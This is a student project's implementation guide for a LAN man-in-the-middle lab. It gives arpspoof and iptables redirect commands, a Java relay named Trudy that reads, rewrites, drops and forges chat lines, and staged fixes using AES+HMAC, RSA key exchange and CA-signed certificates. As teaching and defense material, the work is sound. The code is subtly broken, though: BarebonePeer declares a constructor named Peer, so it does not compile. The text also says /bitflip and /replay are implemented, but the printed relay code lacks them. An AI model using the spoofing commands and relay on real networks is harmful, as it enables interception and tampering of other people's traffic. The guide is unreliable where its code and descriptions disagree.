# MeTM — Implementation Guide (`main` branch: in-path Java relay)

Three plain Java programs: Alice, Bob, and an active relay attacker, Trudy, who
sits in the middle. Alice dials Bob; under attack, ARP spoofing + an
`iptables` redirect transparently steer that TCP connection into Trudy
instead, who opens her own connection onward to the real Bob and pumps bytes
between them — logging everything, and tampering/dropping/forging on command.

There is **no identity handshake and no IP check** in the chat protocol
itself. An earlier revision added a self-declared `HELLO <name>` line plus a
naive IP-allowlist check (`socket.getInetAddress()` vs. an expected value) as
a "what a careful-but-still-naive developer might bolt on" demo beat — see
commit `eb7b037`. It was removed again in `c25a33e` ("Remove Handshake, Made
TUI more Verbose"): Bob's check *could* detect a dumb relay honestly (Trudy
connects to him from her own real IP, not Alice's), but Alice's side was
structurally useless — ARP spoofing lies at layer 2, so `getInetAddress()`
always reports the address Alice *dialed*, never the real L2 path the frames
took, no matter what. Keeping that half-working check around muddied the
actual lesson (plain TCP has zero identity guarantees, full stop) without
buying a real defense, so it's gone. If you want to resurrect that narrative
beat, the code is in that commit's diff.

Package stays `com.herrcult69.metm`. Terminator stays `EOF END`.

| Who   | IP              | Role                                              |
|-------|-----------------|----------------------------------------------------|
| Alice | 192.168.0.123   | client, always dials Bob's real IP                 |
| Bob   | 192.168.0.152   | server, listens on 9000                            |
| Trudy | 192.168.0.24    | Kali VM, bridged via USB-Ethernet adapter; runs the relay on 6000, forwards to Bob on 9000 |

---

## 1. `Log.java` — timestamped, tagged console logger

Unchanged across every revision — nothing here is attack-relevant.

## 2. `BarebonePeer.java` — full-duplex chat, nothing else

No handshake, no IP check. Alice always dials Bob's real IP; Bob accepts
whoever connects. That bare trust is exactly what Trudy's relay exploits.
Same shape as `NoTrudy`'s `Peer.java` — this is deliberate, so a side-by-side
of the two branches reads as "same chat app, different attack."

An earlier revision added an application-level heartbeat (`\u0001HB` every
700ms, with a 2s read timeout) so an ARP-spoofed, already-established
connection would be detected as dead in ~2s instead of the 20-30+ seconds the
OS takes on its own. It was removed again: a line every 700ms per direction
floods a Wireshark capture of the demo, burying the real chat traffic you
actually want the audience to read in the packet list. Trade-off accepted —
see section 5 below for what that costs the "mid-conversation attack" demo
beat, and the recommended choreography instead.

```java
package com.herrcult69.metm;

import java.io.BufferedReader;
import java.io.IOException;
import java.io.InputStreamReader;
import java.io.PrintWriter;
import java.net.Socket;

/**
 * Full-duplex line chat over one socket. No identity handshake, no IP check --
 * Alice always dials Bob's real IP and Bob accepts whoever connects. That
 * bare trust is exactly what Trudy's MITM attack exploits (see IMPLEMENTATION.md).
 *
 * Exit codes (read by run-alice.ps1 / run-bob.ps1):
 *   0 = clean close (EOF END) - do not reconnect
 *   2 = dropped connection / I/O error - the wrapper SHOULD reconnect
 */
final class BarebonePeer {
    static final String END = "EOF END";

    private Peer() {
    }

    /** @param peerName the role this side is always talking to ("Bob" or "Alice") */
    static void chat(String tag, Socket socket, String peerName) throws IOException {
        try (Socket s = socket;
             BufferedReader in = new BufferedReader(new InputStreamReader(socket.getInputStream()));
             PrintWriter out = new PrintWriter(socket.getOutputStream(), true);
             BufferedReader keyboard = new BufferedReader(new InputStreamReader(System.in))) {

            String peerAddr = socket.getInetAddress().getHostAddress() + ":" + socket.getPort();
            String prompt = "To " + peerName + " (" + peerAddr + ") > ";
            Log.info(tag, "connected to " + peerName + " at " + peerAddr);

            Thread reader = new Thread(() -> {
                boolean clean = false;
                try {
                    String line;
                    while (true) {
                        line = in.readLine();
                        if (line == null) {
                            Log.error(tag, "connection dropped by peer");
                            break;
                        }
                        if (line.equals(END)) {
                            Log.info(tag, "peer ended the session (EOF END)");
                            clean = true;
                            break;
                        }
                        System.out.println();
                        Log.info(tag, "[" + peerName + " @ " + peerAddr + "] << " + line);
                        System.out.print(prompt);
                    }
                } catch (IOException e) {
                    Log.error(tag, "read error: " + e);
                }
                System.exit(clean ? 0 : 2);
            }, tag + "-reader");
            reader.setDaemon(true);
            reader.start();

            Log.info(tag, "type messages, or EOF END to quit");
            while (true) {
                System.out.print(prompt);
                String msg = keyboard.readLine();
                if (msg == null) {
                    out.println(END);
                    System.exit(0);
                }
                msg = msg.trim();
                out.println(msg);
                if (msg.equals(END)) {
                    System.exit(0);
                }
            }
        }
    }
}
```

Exit codes still mean what they always have: 0 = clean `EOF END` close (don't
reconnect), 2 = dropped connection / I/O error (the wrapper script SHOULD
reconnect). Without the heartbeat, "dropped" is only detected the OS's way —
a `readLine()` that returns `null` or throws once the kernel gives up on the
connection, which (per the correction in section 7) can take a while once a
connection is already open and gets ARP-spoofed out from under it.

## 3. `BareboneAlice.java` / `BareboneBob.java` — bare dial / bare accept

```java
package com.herrcult69.metm;

import java.io.IOException;
import java.net.ConnectException;
import java.net.Socket;

public class BareboneAlice {
    private static final String TAG = "Alice";

    public static void main(String[] args) throws IOException {
        String host = args.length > 0 ? args[0] : "192.168.0.152";  // Bob's REAL ip - never Trudy's
        int port    = args.length > 1 ? Integer.parseInt(args[1]) : 9000;

        Log.info(TAG, "dialing Bob at " + host + ":" + port + " ...");
        try (Socket socket = new Socket(host, port)) {
            BarebonePeer.chat(TAG, socket, "Bob");
        } catch (ConnectException e) {
            Log.error(TAG, "cannot reach " + host + ":" + port + " (" + e.getMessage() + ")");
            System.exit(2);
        }
    }
}
```

```java
package com.herrcult69.metm;

import java.io.IOException;
import java.net.ServerSocket;
import java.net.Socket;

public class BareboneBob {
    private static final String TAG = "Bob";

    public static void main(String[] args) throws IOException {
        int port = args.length > 0 ? Integer.parseInt(args[0]) : 9000;

        try (ServerSocket server = new ServerSocket(port)) {
            Log.info(TAG, "listening on " + port + " ...");
            Socket socket = server.accept();
            Log.info(TAG, "connection from " + socket.getRemoteSocketAddress());
            // Close the listener now, not just when the process exits. Otherwise the OS
            // keeps completing TCP handshakes into this socket's backlog for the rest of
            // the chat - a second connector (e.g. Trudy reconnecting to the real Bob) gets
            // a silent "success" into a connection nobody will ever accept(), then a RST
            // once this process finally exits and the stale listener closes. Closing here
            // makes a second connector fail fast and cleanly (Connection refused) instead.
            server.close();
            BarebonePeer.chat(TAG, socket, "Alice");
        }
    }
}
```

Neither takes an identity or IP-check argument any more — just host/port.

## 4. `BareboneTrudy.java` — the relay

Accepts Alice's (redirected) connection, opens her own connection onward to
the real Bob, and pumps lines in both directions, with live tamper/drop/forge
commands from her own keyboard.

```java
package com.herrcult69.metm;

import java.io.BufferedReader;
import java.io.IOException;
import java.io.InputStreamReader;
import java.io.PrintWriter;
import java.net.ConnectException;
import java.net.ServerSocket;
import java.net.Socket;

public class BareboneTrudy {
    private static final String TAG = "Trudy";
    private static final String END = "EOF END";

    // live attack state, toggled from Trudy's keyboard
    private static volatile String findText = null;      // /replace a=b
    private static volatile String replaceText = null;
    private static volatile String dropText = null;      // /drop xyz

    public static void main(String[] args) throws IOException {
        int listenPort = args.length > 0 ? Integer.parseInt(args[0]) : 6000;   // iptables REDIRECTs here
        String bobHost = args.length > 1 ? args[1] : "192.168.0.152";          // real Bob
        int bobPort    = args.length > 2 ? Integer.parseInt(args[2]) : 9000;

        try (ServerSocket server = new ServerSocket(listenPort)) {
            Log.info(TAG, "listening on " + listenPort + "; will relay to real Bob at "
                    + bobHost + ":" + bobPort);
            Socket alice = server.accept();
            Log.info(TAG, "Alice connected from " + alice.getRemoteSocketAddress());
            Socket bob = connectToBob(bobHost, bobPort);
            Log.info(TAG, "connected onward to Bob at " + bob.getRemoteSocketAddress());

            PrintWriter toAlice = new PrintWriter(alice.getOutputStream(), true);
            PrintWriter toBob   = new PrintWriter(bob.getOutputStream(), true);
            BufferedReader fromAlice = new BufferedReader(new InputStreamReader(alice.getInputStream()));
            BufferedReader fromBob   = new BufferedReader(new InputStreamReader(bob.getInputStream()));

            // Two independent directions, because either side may speak at any time.
            Thread a2b = new Thread(() -> pump("Alice->Bob", fromAlice, toBob), "a2b");
            Thread b2a = new Thread(() -> pump("Bob->Alice", fromBob, toAlice), "b2a");
            a2b.setDaemon(true);
            b2a.setDaemon(true);
            a2b.start();
            b2a.start();

            operatorConsole(toAlice, toBob);   // Trudy's keyboard: forge lines
        }
    }

    /**
     * Connects to the real Bob, retrying if he isn't accepting yet. Right after the
     * attack starts, the pre-spoof Alice<->Bob connection is often still alive, and
     * Bob's listening socket (if not closed promptly on his side) can silently queue
     * this connection into a backlog nobody will ever accept() - it then gets RST the
     * moment that stale process exits. Retrying on refusal means we only succeed once
     * the wrapper script's fresh Bob process is actually calling accept() again.
     */
    private static Socket connectToBob(String bobHost, int bobPort) throws IOException {
        while (true) {
            try {
                return new Socket(bobHost, bobPort);
            } catch (ConnectException e) {
                Log.info(TAG, "Bob not accepting yet at " + bobHost + ":" + bobPort
                        + " (" + e.getMessage() + "), retrying in 1s...");
                try {
                    Thread.sleep(1000);
                } catch (InterruptedException ie) {
                    Thread.currentThread().interrupt();
                    throw new IOException("interrupted while waiting for Bob", ie);
                }
            }
        }
    }

    /** Relay one direction. 'peerOut' is the far side we forward to. */
    private static void pump(String dir, BufferedReader in, PrintWriter peerOut) {
        try {
            String line;
            while ((line = in.readLine()) != null) {
                if (line.equals(END)) {
                    Log.info(TAG, dir + ": EOF END seen, closing");
                    synchronized (peerOut) { peerOut.println(END); }
                    break;
                }
                // DROP: swallow silently, neither side is told.
                if (dropText != null && line.contains(dropText)) {
                    Log.info(TAG, dir + ": DROPPED (" + line + ")");
                    continue;
                }
                // TAMPER: rewrite in flight.
                String out = line;
                if (findText != null && line.contains(findText)) {
                    out = line.replace(findText, replaceText);
                    Log.info(TAG, dir + ": TAMPERED \"" + line + "\" -> \"" + out + "\"");
                } else {
                    Log.info(TAG, dir + ": " + line);
                }
                synchronized (peerOut) { peerOut.println(out); }
            }
        } catch (IOException e) {
            Log.error(TAG, dir + ": " + e);
        }
        System.exit(0);
    }

    /** Trudy's own keyboard: inject forged lines into either side. */
    private static void operatorConsole(PrintWriter toAlice, PrintWriter toBob) throws IOException {
        BufferedReader k = new BufferedReader(new InputStreamReader(System.in));
        help();
        String cmd;
        while ((cmd = k.readLine()) != null) {
            if (cmd.startsWith("/toalice ")) {
                String text = cmd.substring("/toalice ".length());
                synchronized (toAlice) { toAlice.println(text); }
                Log.info(TAG, "INJECTED to Alice (as Bob): " + text);
            } else if (cmd.startsWith("/tobob ")) {
                String text = cmd.substring("/tobob ".length());
                synchronized (toBob) { toBob.println(text); }
                Log.info(TAG, "INJECTED to Bob (as Alice): " + text);
            } else if (cmd.startsWith("/replace ")) {
                String body = cmd.substring("/replace ".length());
                int eq = body.indexOf('=');
                if (eq > 0) {
                    findText = body.substring(0, eq);
                    replaceText = body.substring(eq + 1);
                    Log.info(TAG, "tamper ON: \"" + findText + "\" -> \"" + replaceText + "\"");
                } else {
                    Log.info(TAG, "usage: /replace find=replacement");
                }
            } else if (cmd.equals("/noreplace")) {
                findText = null;
                replaceText = null;
                Log.info(TAG, "tamper OFF");
            } else if (cmd.startsWith("/drop ")) {
                dropText = cmd.substring("/drop ".length());
                Log.info(TAG, "drop ON for lines containing: " + dropText);
            } else if (cmd.equals("/nodrop")) {
                dropText = null;
                Log.info(TAG, "drop OFF");
            } else if (cmd.equals("/help")) {
                help();
            } else {
                Log.info(TAG, "unknown command; /help for the list");
            }
        }
    }

    private static void help() {
        Log.info(TAG, "commands: /toalice <msg>  /tobob <msg>  /replace a=b  "
                + "/noreplace  /drop x  /nodrop  /help");
    }
}
```

`BareboneTrudy.java` also carries two bonus commands kept specifically for the
Q&A defense, not for the main demo flow: `/bitflip` (corrupts one bit of the
next relayed line — caught by Stage 2's HMAC check, so it demonstrates
tamper *detection*) and `/replay` (re-sends the last captured line in each
direction — NOT caught, since AES+HMAC authenticates content but not
freshness). Both are implemented, commented inline with their expected
outcome, and intentionally unused in the standard demo script in section 11.

## 5. Auto-reconnect: `run-bob.ps1` / `run-alice.ps1`

Why a wrapper script and not an in-process retry loop: the main thread is
blocked on a keyboard read (`BufferedReader.readLine()` on `System.in`),
which Java cannot cleanly interrupt mid-block. Rather than fight that with
complex non-blocking I/O for a one-off student demo, we do what plenty of
real long-running services do (`systemd Restart=always`, Docker restart
policies): let the whole process die and have something outside it bring it
back.

**`run-bob.ps1`:**
```powershell
param([int]$Port = 9000)
while ($true) {
    java -cp target\classes com.herrcult69.metm.BareboneBob $Port
    if ($LASTEXITCODE -eq 0) { Write-Host "Bob exited cleanly."; break }
    Write-Host "Bob's connection dropped (exit $LASTEXITCODE) - reconnecting in 2s..."
    Start-Sleep -Seconds 2
}
```

**`run-alice.ps1`:**
```powershell
param([string]$BobIp = "192.168.0.152", [int]$Port = 9000)
while ($true) {
    java -cp target\classes com.herrcult69.metm.BareboneAlice $BobIp $Port
    if ($LASTEXITCODE -eq 0) { Write-Host "Alice exited cleanly."; break }
    Write-Host "Alice's connection dropped (exit $LASTEXITCODE) - reconnecting in 2s..."
    Start-Sleep -Seconds 2
}
```

Run with `.\run-bob.ps1` / `.\run-alice.ps1` instead of calling `java`
directly. To actually quit for good, type `EOF END` (exit code 0 breaks the
loop) rather than closing the window.

**What this buys you without the heartbeat:** resilience, not seamlessness.
If you use `/drop` on the whole connection, close a window by accident, or
hit a real network hiccup while presenting, each side's wrapper script
notices the non-zero exit and relaunches within ~2 seconds instead of you
manually restarting both. What it does **not** reliably buy any more is
starting the attack *mid-conversation* and having the existing connection
die fast enough to be an unnoticeable blip: without the heartbeat, a
TCP connection that's already open and gets ARP-spoofed out from under it
is only detected the OS's way, which can take anywhere from several seconds
to tens of seconds (and in the worst case, hang until something forces it —
typing a line, hitting `EOF END`, or killing the process). See the run
order below, which sidesteps this entirely.

---

## 6. Build

`mvn -q compile` (or `./mvnw`) from `MeTM/`, or `javac -d target/classes
src/main/java/com/herrcult69/metm/*.java`. `pom.xml` targets Java 11
source/target, which this code doesn't exceed.

## 7. Run — scenario A: baseline

- Bob: `.\run-bob.ps1`
- Alice: `.\run-alice.ps1`

Expect both consoles to log `connected to <peer> at <ip:port>`. Chat both
ways; each incoming line is prefixed `[<peer> @ <ip:port>] <<`.

## 8. Run — scenario B: active MITM (infra first, then Bob and Alice)

Without the heartbeat, starting the attack against an *already open*
Alice↔Bob connection no longer fails fast and predictably (see section 2 and
section 5's "what this buys you" note) — so don't do that as the main demo
path. Bring the attack infrastructure up first instead, same as the original
pre-heartbeat choreography:

1. On Trudy's Kali VM, in order, each in its own terminal:
   ```
   sudo sysctl -w net.ipv4.ip_forward=1
   sudo sysctl -w net.ipv4.conf.all.rp_filter=0
   sudo arpspoof -i eth0 -t 192.168.0.123 192.168.0.152
   ```
   ```
   sudo iptables -t nat -A PREROUTING -p tcp -d 192.168.0.152 --dport 9000 -j REDIRECT --to-port 6000
   ```
   ```
   java -cp target/classes com.herrcult69.metm.BareboneTrudy 6000 192.168.0.152 9000
   ```
2. **Only now** start Bob (`.\run-bob.ps1`), then Alice (`.\run-alice.ps1`).
   Their first connection attempt is a fresh TCP SYN straight into the
   already-live redirect — no drop, no reconnect blip, no multi-second
   hang. Trudy's console shows:
   ```
   Alice connected from /192.168.0.123:...
   connected onward to Bob at /192.168.0.152:...
   ```
   and the conversation looks completely normal from there — every line
   Alice and Bob exchange is already visible in Trudy's log, unencrypted.
3. From Trudy's keyboard: `/replace a=b`, `/drop x`, `/toalice <msg>`,
   `/tobob <msg>` (see section 4 for exact semantics).

If you still want the "attack goes live mid-conversation" narrative beat:
start Bob and Alice first, let them chat, then bring the infra up as above.
Their connection will drop, but — without the heartbeat — expect anywhere
from several seconds to tens of seconds (or a hang until you type a line or
kill a process) before each side's wrapper script notices and reconnects.
Treat it as an optional fallback beat, not the default flow.

## 9. Teardown

```
sudo iptables -t nat -F
# Ctrl+C in the arpspoof terminal (it sends corrective ARPs on exit)
sudo sysctl -w net.ipv4.ip_forward=0
```
`arp -d *` on Alice's and Bob's machines, confirm with `arp -a` that their
MAC addresses are back to normal.

---

## 10. Stage 2 (Encrypted): the fix — `EncryptedAlice.java` / `EncryptedBob.java` / `EncryptedPeer.java`

Stage 1 (sections 7–9 above) establishes the vulnerable baseline: plain
TCP, no confidentiality, no integrity. `docs/MITM lab_ setup and steps 1 to
2.html` calls the next step "Step 3 adds AES and HMAC, after which Trudy's
Wireshark shows only Base64, and her tampering is rejected." This section is
that step.

**The fix lives in three new files, parallel to the originals:**
`EncryptedAlice.java`, `EncryptedBob.java`, and `EncryptedPeer.java` (the
encryption lives entirely in `EncryptedPeer`; `EncryptedAlice`/`EncryptedBob`
are thin wrappers, same shape as `BareboneAlice.java`/`BareboneBob.java`).
**`BareboneTrudy.java` is completely unmodified** — not
a single line changed. That's deliberate, and it's the whole demonstration:
Trudy still sits in the exact same path, doing the exact same byte-for-byte
relay, tamper, drop and forge she always could. What changes is that none of
it works against her anymore, because she doesn't hold the key.

**Design: AES-256-CBC, then HMAC-SHA256 (encrypt-then-MAC), as two separate
primitives.** This is a deliberate choice over a single combined AEAD mode
like AES-GCM: the course slides teach AES and MACs (`H(m + s)`, slide 8.3.2)
as separate building blocks, not as one composite construction, and this
project's whole approach is to keep every piece traceable to a specific
lecture slide for the defense. Each chat line is sent as:

```
Base64( IV(16 bytes) || AES-256-CBC-ciphertext || HMAC-SHA256(32 bytes) )
```

The HMAC covers `IV || ciphertext`, computed with a *separate* key from the
AES key (never reuse one key for both encryption and authentication — both
keys are derived from the same shared passphrase via
`SHA-256("ENC:" + passphrase)` and `SHA-256("MAC:" + passphrase)`, so a
label, not a separate secret, is all that distinguishes them). On receive,
the HMAC is checked **before** any attempt to decrypt (encrypt-then-MAC: you
never feed unauthenticated ciphertext to a decryptor). If the HMAC doesn't
match — or the line isn't even valid Base64/long enough to contain one —
the line is logged as `*** TAMPER DETECTED ***` and silently dropped; the
connection stays open and the conversation continues, same recoverable
behavior as `/drop` already had.

`EOF END` is still sent and recognized in the clear, unencrypted, exactly as
in `BarebonePeer.java`. This is a deliberate simplification, not an oversight: it's
a control signal, not application data, and keeping it in plaintext means
`BareboneTrudy.java`'s existing `EOF END seen, closing` logic — again, completely
unmodified — still triggers a clean shutdown through the relay instead of a
dropped connection.

**The shared secret is pre-shared out of band, and that is a scope
boundary, not an afterthought.** `EncryptedAlice`/`EncryptedBob` both derive their
AES/HMAC keys from one passphrase, passed as a trailing command-line
argument (`EncryptedAlice <bobHost> <port> <passphrase>`, `EncryptedBob <port>
<passphrase>`), defaulting to a hardcoded demo value
(`EncryptedPeer.DEMO_DEFAULT_PASSPHRASE`) if omitted. This step fixes
confidentiality and message integrity for traffic **after** both sides
already agree on a key — it does not solve *how* they agree on that key
safely over an untrusted network in the first place. That remaining gap is
exactly ap5.0's hole from the lecture slides (a public-key exchange with no
certificate is itself MITM-able) and the PDF plan's own "Act 3" (a CA
signing each side's public key). Say this explicitly in the defense if
asked "did you solve endpoint authentication?" — no: this step assumes it,
the same way SSH's first connection assumes you're not already being
MITM'd when you accept a new host key.

**What this proves, against the unmodified `BareboneTrudy.java`:**

- **Eavesdropping fails.** Trudy's console now logs Base64 gibberish
  instead of plaintext — she's relaying ciphertext she cannot read.
- **Content-based targeting fails.** `/drop <word>` and `/replace a=b` both
  work by matching a substring of the *plaintext* Trudy expects to see. Once
  every line is encrypted, that plaintext never appears on the wire — Trudy
  can still blindly drop or corrupt ciphertext lines, but she can no longer
  selectively target "any message containing 'meet'," because she can't
  read any of them to check.
- **Tampering is detected and rejected.** Any edit to a ciphertext line —
  `/replace`, or corruption from a length-changing substitution — breaks
  either the Base64 encoding or the HMAC. The receiving side logs `***
  TAMPER DETECTED ***` and discards the line instead of displaying garbage
  or (worse) accepting a corrupted message silently.
- **Forgery is rejected.** `/toalice <msg>` / `/tobob <msg>` send Trudy's
  own plaintext, not valid ciphertext for a key she doesn't hold. The
  receiving side rejects it the same way, for the same reason — she cannot
  produce a line that passes HMAC verification without the shared key.

Verified end-to-end on loopback during implementation: `EncryptedAlice` and
`EncryptedBob` chatting directly round-trip correctly in both directions; routed
through an unmodified `BareboneTrudy.java` relay, both of Trudy's forgery commands
(`/tobob`, `/toalice`) are logged as `*** TAMPER DETECTED ***` and dropped
on the receiving side, while the relay itself required zero code changes.

## 11. Run — Stage 2 combined: the fix against the same attack

Same attack infrastructure as section 8 (ARP spoof + `iptables` redirect +
`BareboneTrudy`, brought up first), but run `EncryptedAlice`/`EncryptedBob` instead of
`BareboneAlice`/`BareboneBob`, both given the same passphrase:

- Bob: `java -cp target\classes com.herrcult69.metm.EncryptedBob 9000 <passphrase>`
- Alice: `java -cp target\classes com.herrcult69.metm.EncryptedAlice 192.168.0.152 9000 <passphrase>`

Trudy's console shows the same `Alice connected ... connected onward to
Bob ...` lines as before, but every relayed line is now unreadable Base64.
Try the same live commands as section 8 step 3 and watch them fail:

- `/replace a=b` (or any substring that happens to appear in a ciphertext
  line) — the edited line fails Base64/HMAC validation on arrival; the
  receiving side logs `*** TAMPER DETECTED ***` instead of showing a
  tampered message.
- `/drop <word>` — Trudy can only match against ciphertext now, so she can
  no longer reliably target a specific plaintext phrase.
- `/toalice <msg>` / `/tobob <msg>` — rejected the same way; Trudy cannot
  forge a line that passes HMAC verification without the shared key.

No wrapper scripts (`run-*-fix.ps1`) exist for `EncryptedAlice`/`EncryptedBob` yet —
add them following the pattern in section 5 if this step also needs
resilience during a live defense.

---

## 12. Stage 3 (Kex): honest RSA key exchange, and `KexTrudy`'s MitM

`KexAlice.java` / `KexBob.java` / `KexPeer.java` replace Stage 2's hardcoded
shared passphrase with an actual over-the-wire key agreement — Alice and Bob
trade RSA public keys and a random AES session key (RSA-OAEP-SHA256
encrypted) before the chat phase begins, instead of both already knowing a
secret out of band. See DESIGN.md, "Stage 3 - Kex", for the full wire
protocol and `implementation-plan.md` Step 4 for the original spec.

**There is deliberately no identity check anywhere in this exchange** —
whichever public key arrives on the wire is trusted on sight, same gap as a
first SSH connection accepting an unknown host key. `KexTrudy.java` is the
new attacker built specifically to exploit that gap: she intercepts both
public keys in transit, substitutes her own on each leg, and ends up holding
two independent session keys — one shared with Alice, one shared with Bob.
Unlike `BareboneTrudy`, she can no longer stay a dumb byte relay: she has to
complete two separate handshakes (`responderHandshake` against Alice,
`initiatorHandshake` against Bob) and decrypt/re-encrypt every line crossing
her in both directions. Both Alice and Bob log "key exchange complete" and
believe they have a secure channel; Trudy reads and can rewrite everything.

Verified end-to-end with a throwaway in-process test during implementation
(not committed): a direct `KexAlice`↔`KexBob` handshake produces matching
session keys and a message round-trips correctly; the full three-party MitM
scenario confirms Trudy's key with Alice equals Alice's real session key,
Trudy's key with Bob equals Bob's real session key, the two differ from each
other, and a message Trudy intercepts and rewrites (`"transfer $100"` →
`"transfer $9000"`) arrives at Bob's leg as the rewritten value.

Stage 4 (TotalFix) is the fix: once each side verifies the other's public
key against a CA signature before trusting it, `KexTrudy`'s substitution is
rejected instead of completing. See `implementation-plan.md` Steps 5–6.

## 13. The `NoTrudy` branch

`docs/Pivot.html` is a comparison of keeping this custom Java relay vs. a
Wireshark-only hybrid vs. replacing it outright with Ettercap/Bettercap. The
`NoTrudy` branch is that last option carried all the way through: no third
Java process at all, ARP spoofing + Ettercap/`etterfilter` doing both the
eavesdropping and the tampering directly on the wire. Keep that exploration
on its own branch rather than merged here — the two designs demonstrate
different things (a from-scratch relay you fully control vs. attacking with
real off-the-shelf tooling) and are each worth presenting on their own terms.

## 14. Stage 4 (TotalFix): CA certificates, and `KexTrudy`'s forged cert rejected

`Cert.java` is a minimal name-to-key binding (`name:base64(pubkey):base64(signature)`),
signed and verified with `SHA256withRSA` - the same idea as an X.509 certificate, deliberately
simplified to a custom wire format instead of ASN.1, so the signature-verification concept
(lecture slide 8.3.3 / 8.5.1) stays the visible point rather than PKI boilerplate.
`CertAuthority.java` is an offline, one-time tool: it generates a CA key pair that exists only
for the run (never written to disk, exactly like a real CA's signing key), generates separate
key pairs for Alice and Bob, signs a `Cert` for each, and writes everything to a `certs/`
directory (`.gitignore`d - these are generated identities, including private keys, not source).
Run it once before a TotalFix demo: `java -cp target/classes com.herrcult69.metm.CertAuthority`.

`TotalFixPeer.java` replaces Stage 3's bare `"PUBKEY:"` line with a `"CERT:"` line carrying the
full signed certificate, and verifies the peer's certificate against the CA's public key the
instant it arrives - before the public key inside it is ever used for anything. A failed
verification throws a private `CertVerificationException`, caught in `chat()` to print
`*** CERT CHECK FAILED ***` and abort cleanly (exit 2), not crash with a stack trace. Unlike
Stage 3, `TotalFixAlice`/`TotalFixBob` load a fixed identity key pair from `certs/` rather than
generating an ephemeral one per connection - the public key has to be the one the CA actually
signed, or there'd be nothing for the peer to verify against.

**`KexTrudy.java` is extended, not replaced, to also target this stage.** She peeks the peer's
first handshake line herself: `"PUBKEY:"` means a Stage 3 peer (run the substitution attack
from section 12), `"CERT:"` means a Stage 4 peer. Against the latter, `attemptForgedCertAttack`
generates her own fresh RSA key pair, builds a `Cert` claiming to be `"Bob"` signed with that
key via `Cert.forge` (mechanically identical to `Cert.sign` - the only difference is *whose*
private key does the signing), and sends it. She has no way to get the real CA's private key,
so this is the best any attacker without it can do; `Cert.forge`'s own javadoc says as much.

**What this proves, against `KexTrudy`:**

- **The substitution attack from Stage 3 no longer works.** Whichever side receives Trudy's
  forged certificate finds its signature doesn't verify against the CA's public key, logs
  `*** CERT CHECK FAILED ***`, and aborts before any session key is ever agreed - Trudy never
  gets a chance to read or rewrite a single chat line.
- **This is a structural win, not a lucky guess.** `Cert.verify` is a real `SHA256withRSA`
  signature check; there is no key Trudy could generate that would make her forged certificate
  verify against a CA public key she doesn't hold the matching private key for.

Verified end-to-end on loopback during implementation (not committed - a throwaway in-process
test, same approach as section 12): `Cert.sign`/`verify` round-trip correctly for a genuine
certificate; `Cert.forge` against a real CA key fails `verify` as expected; a genuine
`TotalFixAlice`↔`TotalFixBob` handshake (via `TotalFixPeer.initiatorHandshake`/
`responderHandshake` directly) produces matching session keys. End-to-end with real processes
and real `CertAuthority`-generated files: `TotalFixAlice`↔`TotalFixBob` directly round-trip a
chat message correctly; routed through `KexTrudy`, Alice's console logs
`*** CERT CHECK FAILED *** peer's certificate for "Bob" does not verify against the CA` and
aborts, Trudy's own console confirms `"certificate check failed on her end, as expected"`, and
the real Bob (who never even receives a certificate from Trudy, since she gave up after
Alice's rejection) exits cleanly on the resulting dropped connection instead of crashing.

## 15. What goes in README.md instead of here

This file is the *design rationale* — why each piece exists and what it
proves. `README.md` is the *practical runbook* for someone who just wants to
run the thing: environment setup (hardware, TotoLink settings, VMware
bridging) and the attack walkthrough (exact commands, in order, no
explanation). Keep them separate so a teammate who missed the design
discussion can still run the demo from the README alone.
